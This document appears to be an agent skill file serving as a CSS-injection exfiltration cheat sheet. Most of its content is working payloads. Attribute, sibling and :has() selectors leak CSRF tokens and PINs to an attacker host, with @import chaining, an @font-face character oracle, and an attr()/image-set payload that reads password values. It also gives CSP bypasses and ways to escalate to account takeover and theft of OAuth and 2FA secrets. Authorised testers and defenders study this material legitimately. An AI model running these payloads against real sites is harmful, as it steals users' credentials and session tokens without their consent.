---
name: css-injection
description: "CSS injection / data exfiltration. Use when you can inject CSS or a <style> block (but not JS, e.g. CSP blocks script) and want to leak tokens, input values or text."
metadata:
  user-invocable: "true"
---

# CSS Injection

## Shortcut
When you can inject CSS but not JS, leak secrets with attribute selectors that trigger a background-image request on match. Brute-force a token char-by-char with `[value^="a"]`, exfiltrating each prefix to your server. Use `@import` chaining (SIC) to avoid reloads, `@font-face unicode-range` as a char-presence oracle, and `attr()`+`image-set()` to read an input value directly.

## Detection
- Inject `*{background:url(//YOURHOST/hit)}` — a hit on your server confirms CSS executes.
- Confirm you can target a secret element: `input[name=csrf][value^="a"]{...}` fires only when the prefix matches.
- False positives: injected CSS that's sanitized/escaped, or a value in a hidden input you can't style (use a sibling selector instead).

## Payloads
Steal token prefix-by-prefix (loop a->z0-9, extend on each hit):
```css
input[name="csrf"][value^="a"]{background:url(//attacker/?a)}
input[name="csrf"][value^="ab"]{background:url(//attacker/?ab)}
```
Hidden input -> style a visible sibling:
```css
input[name="csrf"][value^="a"] + * {background:url(//attacker/?a)}
div:has(input[value="1234"]){background:url(//attacker/?pin=1234)}
```
Blind exfil via import chaining (no reload):
```html
<style>@import url(//attacker/staging?len=32)</style>
```
`@font-face` char-presence oracle:
```css
@font-face{font-family:p;src:url(//attacker/?A);unicode-range:U+0041}
#secret{font-family:p}
```
Read a value directly (`attr()`+`image-set`, cross-origin stylesheet):
```css
input[name="password"]{background:image-set(attr(value))}   /* -> GET /<value> */
```

## Bypasses
- JS blocked by CSP but `style-src` allows inline/import -> CSS exfil still works.
- Speed up: assign prefix check to `background` and suffix (`value$=`) to `border-image` to halve rounds.
- Ligature/scrollbar width oracle ([fontleak](https://github.com/adrgs/fontleak)) when network requests per-char are blocked.

## Escalation & Impact
- Exfiltrate CSRF token -> chain into CSRF/ATO; exfiltrate PII, PINs, OAuth tokens, 2FA secrets shown on the page.
- Demonstrate by recovering one real secret value end-to-end.

## Tools
- [blind-css-exfiltration](https://github.com/hackvertor/blind-css-exfiltration), [sic](https://github.com/d0nutptr/sic), [fontleak](https://github.com/adrgs/fontleak).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSS%20Injection
- https://portswigger.net/research/blind-css-exfiltration
